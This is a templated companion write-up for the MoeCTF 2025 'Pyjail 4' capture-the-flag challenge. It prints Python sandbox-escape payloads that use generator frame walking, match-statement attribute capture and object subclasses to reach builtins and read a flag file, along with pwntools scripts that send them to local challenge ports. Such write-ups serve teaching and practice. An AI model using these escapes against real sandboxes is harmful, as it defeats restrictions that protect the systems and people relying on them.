# Pyjail 4

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D1B289AEA8B2073C`
> Repository: XDSEC/MoeCTF_2025
> Original path: writeups/lo4pca/Misc/Pyjail(4和5).md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/lo4pca/Misc/Pyjail(4和5).md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

Public moectf 2025 write-up for Pyjail 4.

## Concept

Public moectf 2025 write-up for Pyjail 4.

## Objective

Reproduce the documented solution for Pyjail 4 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
q = (q.gi_frame.f_back.f_globals for _ in [1])
g = [*q][0]
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
from pwn import *
code="""
def get_flag():
    def f():
        yield g.gi_frame.f_back.f_back.f_back
    g = f()
    frame=[*g][0]
    print(frame.f_builtins['open']('/tmp/flag.txt').read())
get_flag()
"""
p=remote('localhost',36271)
p.recvuntil("Please enter the reverse of '")
p.sendlineafter(": ",p.recv(8)[::-1])
p.sendlineafter(": ",base64.b64encode(code.encode()))
print(p.recvline())
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```py
match str():
    case str(__class__=x):
        print(x==''.__class__)
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
from pwn import *
code="""
match object:
    case object(__getattribute__=getattribute):
        pass
subclasses=getattribute(object,"__subclasses__")
loader=subclasses()[134]
raise Exception(getattribute(loader,"get_data")("/tmp/flag.txt","/tmp/flag.txt"))
"""
p=remote('localhost',32797)
p.recvuntil("Please enter the reverse of '")
p.sendlineafter(": ",p.recv(8)[::-1])
p.sendlineafter(": ",base64.b64encode(code.encode()))
print(p.recvline())
```

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `writeups/lo4pca/Misc/Pyjail(4和5).md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/writeups/lo4pca/Misc/Pyjail(4和5).md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
